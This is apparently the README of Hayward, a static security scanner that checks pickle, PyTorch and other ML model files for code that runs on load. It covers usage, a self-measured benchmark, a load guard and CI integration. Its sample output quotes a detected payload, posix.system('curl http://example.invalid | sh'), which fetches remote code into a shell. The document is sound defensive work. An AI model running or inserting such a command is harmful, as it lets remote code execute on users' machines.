# Hayward

<!-- mcp-name: io.github.hedgerow-dev/hayward -->

**Scan a pickle or PyTorch model file before you load it.**

Hayward is an open-source (MIT) static security scanner for machine-learning model files.
It reads .pt, .pkl and .bin files without running them, and tells you whether loading a checkpoint would run code.
It also reads joblib, GGUF, SafeTensors, ONNX and Keras files, plus Hugging Face `config.json`.

![License MIT](https://img.shields.io/badge/license-MIT-013D5A?style=flat-square&labelColor=013D5A)
![Python 3.10+](https://img.shields.io/badge/python-3.10%2B-013D5A?style=flat-square&labelColor=013D5A)
![Rules 53](https://img.shields.io/badge/rules-53-013D5A?style=flat-square&labelColor=013D5A)
![Dependencies 1](https://img.shields.io/badge/dependencies-1-708C69?style=flat-square&labelColor=013D5A)
![Scan makes no outbound calls](https://img.shields.io/badge/scan_outbound_calls-none-F4A25B?style=flat-square&labelColor=013D5A)
[![GitHub Marketplace](https://img.shields.io/badge/marketplace-hayward_model_scan-013D5A?style=flat-square&labelColor=013D5A&logo=github)](https://github.com/marketplace/actions/hayward-model-scan)

## Check a .pt or .pkl file before torch.load

Needs Python 3.10 or newer. `hayward scan` makes no network calls.

```bash
pip install hayward
hayward scan ./models
```

```
CRITICAL MFV-PICKLE-001  checkpoints/model.pt
         Pickle file references unsafe callable(s) that grant code/command
         execution on load: posix.system('curl http://example.invalid | sh').

1 finding(s): 1 critical
```

Do not load a file that comes back CRITICAL. A clean report means Hayward read the file and recognised nothing dangerous. It does not mean the model is safe.

## Hayward vs ModelAudit, ModelScan, picklescan and fickling

We build Hayward and wrote the benchmark harness, so every number here is self-measured. We also wrote 26 of the attacks. This is base installs on one corpus, not a like-for-like accuracy ranking.

| Scanner (version tested) | Files with a verdict, of 248 | Benign files blocked at default gate | PickleCloak exploits blocked, of 57 | PickleCloak chains blocked, of 97 |
|---|---|---|---|---|
| Hayward 1.16.1 | 248 | 0 of 222 | 46 | 56 |
| ModelAudit 0.2.54 | 248 | 90 of 222 | 57 | 97 |
| ModelScan 0.8.8 | 93 | 0 of 80 | 0 | 0 |
| picklescan 1.0.5 | 216 | 1 of 192 | 27 | 41 |
| fickling 0.1.13 | 111 | 90 of 94 | 57 | 97 |

Where rivals win: ModelAudit and fickling block every PickleCloak file. They also block 41% and 96% of the benign files they read.
Where Hayward misses: its default gate (HIGH or CRITICAL) let through 11 of 57 exploits and 41 of 97 chains. With `--fail-on low` it blocks 51 and 91, and still blocks no benign file in this set.
Hayward was measured on 1.16.1. Current PyPI is 1.19.0. Full method, per-file results and limits: [Clean, or Just Not Alarmed?](https://hedgerow.dev/blog/clean-or-just-not-alarmed-full)

Or [try it in your browser](https://huggingface.co/spaces/hedgerow-dev/hayward).
Paste a Hub repo id and the Space scans it server-side, reading only the bytes
that can run code, not the weights. Or drop a checkpoint on the page: the same
scanner runs in WebAssembly and the file stays on your machine.

Follow [@Hedgerowdotdev](https://x.com/Hedgerowdotdev) on X for releases and research.

## Guard the load itself

A scan checks a file before you load it. The guard checks it while you do:

```python
import hayward.guard  # pickle.load, joblib.load, numpy.load and torch.load now refuse dangerous calls
```

It also stops `from_pretrained(..., trust_remote_code=True)` from running a
repo's own Python code, unless you name the repo with
`hayward.guard.install(remote_code=["org/name"])`.

Each load is scanned first, then every function the file asks for is checked
before it runs. The default mode raises the bar but is not a sandbox. For
files you do not trust, `hayward.guard.install(strict=True)` refuses anything
not on the known-safe list. With `hayward.guard.install(verified="strict")`, a
file loads only if the signed verdict log vouches for its exact bytes. The
[usage guide](docs/usage.md#load-guard) lists what it does not cover.

## Let your coding agent check first

```bash
pip install "hayward[mcp]"
claude mcp add hayward -- hayward mcp
```

![Claude Code calls Hayward over MCP, refuses a booby-trapped checkpoint and clears a normal one](https://raw.githubusercontent.com/hedgerow-dev/hayward/main/docs/media/mcp-demo.gif)

## The problem

`torch.load`, `joblib.load` and `numpy.load(allow_pickle=True)` execute code
from the file they read. That is not a bug, it is what pickle does.

The file is named `pytorch_model.bin`, and the `.bin` is doing a lot of work
in that sentence. It is a program. Loading it is running it, on your laptop,
with your credentials, as you.

## Who it is for

Teams that pull checkpoints from public hubs and want the check to run in a CI
pipeline, on a laptop, or inside a regulated environment where nothing is
allowed to leave the network.

## What makes it different

**It stays quiet.** A gate that cries wolf gets switched off, so it is built to
report real models cleanly and reserve the INFO tier for content it could not
verify. Any figures we quote are **self-measured and not independently
reproducible**; [Accuracy](docs/accuracy.md) sets out what it does and does not
support, and the harness runs it against your own corpus.

**It tells you when it could not look.** A container it could not fully walk,
or content it could not verify, gets an explicit coverage finding rather than
a clean verdict, and a parse error never erases what was already found.
Attackers hide payloads behind deliberate parse errors, so a payload followed
by junk still scans as critical. One honest limit: bytes that match no model
format at all, from the first byte, report nothing.

**It catches gadgets nobody has listed.** Unknown callables are judged by the
arguments they were handed, not by their name. A URL, a shell command, a host
and port. That is what generalises past the deny list.

**It installs anywhere.** One dependency, no model framework, no native
extensions, and `hayward scan` makes no network calls. Python 3.10 and up.

**It fits a build.** Documented exit codes, JSON output, a threshold you set.

## What it scans

| | Formats |
|---|---|
| **Pickle, and everything that wraps it** | PyTorch (zip, legacy and `.ptl` mobile), joblib, NumPy `.npy` / `.npz`, TorchServe `.mar`, NVIDIA NeMo, skops |
| **Tensor containers** | SafeTensors, GGUF, TFLite |
| **Graph formats** | ONNX, TensorFlow SavedModel, Keras (H5 and `.keras`), PMML |
| **Repo config** | HuggingFace `config.json` / `tokenizer_config.json` (`auto_map`, `trust_remote_code`, and Jinja `chat_template` injection) |

26 extensions in total. **Format comes from magic bytes**, so a payload
renamed `weights.safetensors`, or `weights.dat`, or given no extension at
all, does not walk past on the strength of its name. A directory scan still
finds its candidates by extension first, since sniffing a whole tree means
reading it: [coverage](docs/coverage.md) states that limit.

## Ways to run it

```bash
hayward scan ./models                          # command line
hayward scan ./models -f html -o report.html   # shareable report
hayward-gui                                    # desktop window
```

Before you download from the Hub, or to keep a record of what you checked:

```bash
hayward hub org/name                           # scan a Hub repo, no full download
hayward lock org/name -o hayward.lock.json     # pin the commit and every file hash
hayward verify org/name                        # check the signed published verdict
hayward scan ./models --receipt receipt.intoto.json   # write a scan receipt
hayward explain model.pt                       # show what a pickle would do
```

These use the network where they name a repo; `hayward scan` itself never
does. The [usage guide](docs/usage.md#scan-a-hub-repo) covers each one.

```python
from hayward import ModelFileScanner
findings = ModelFileScanner().scan_directory(Path("models"))
```

Or as the [load guard](#guard-the-load-itself), a
[pre-commit hook](docs/usage.md#pre-commit), or an
[MCP server](#let-your-coding-agent-check-first) a coding agent calls before
it loads a model.

And in CI, as a GitHub Action that fails the build and uploads SARIF to code
scanning:

```yaml
- uses: hedgerow-dev/hayward@v1
  with:
    path: models
    fail-on: high
```

See the [GitHub Action guide](docs/github-action.md), or the
[listing on GitHub Marketplace](https://github.com/marketplace/actions/hayward-model-scan).

## What a clean result means

That Hayward read the files and recognised nothing dangerous in them. Not that
the model is safe. It is a smoke alarm, not a survey of the building, and
[coverage](docs/coverage.md) is the page where it owns up to the rooms it
could not get into.

## Documentation

- [Usage](docs/usage.md): CLI reference, exit codes, CI, pre-commit, the GUI, the MCP server, the Python API, the load guard
- [Rules](docs/rules.md): all 53 rules with severities and CWE mappings
- [Coverage](docs/coverage.md): what it does when it cannot read a file, and why that is a finding
- [How it works](docs/how-it-works.md): how it reads pickle without running it, and how unknown callables are judged by their arguments
- [GitHub Action](docs/github-action.md): run the scan in CI and upload SARIF to code scanning
- [Reproducible builds](docs/reproducible-builds.md): the Docker image and the browser-demo build pipeline
- [Accuracy](docs/accuracy.md): measured results, the caveats, and where it loses

## Contributing

The most useful contribution is a file Hayward gets wrong. False alarms count
just as much as misses. A scanner nobody trusts is a scanner nobody runs, and
then it may as well not exist.

```bash
git clone https://github.com/hedgerow-dev/hayward
cd hayward && pip install -e ".[dev]" && pytest
```

## Security

Report vulnerabilities in Hayward to hello@hedgerow.dev rather than in an
issue. Input that crashes the scanner counts: under a CI gate, a crash is
indistinguishable from a scan that never ran.

## Licence

MIT. See [LICENSE](LICENSE) and [NOTICE](NOTICE).

A *hayward* was the parish officer who walked the hedges, checked the gaps and
impounded whatever had got through.
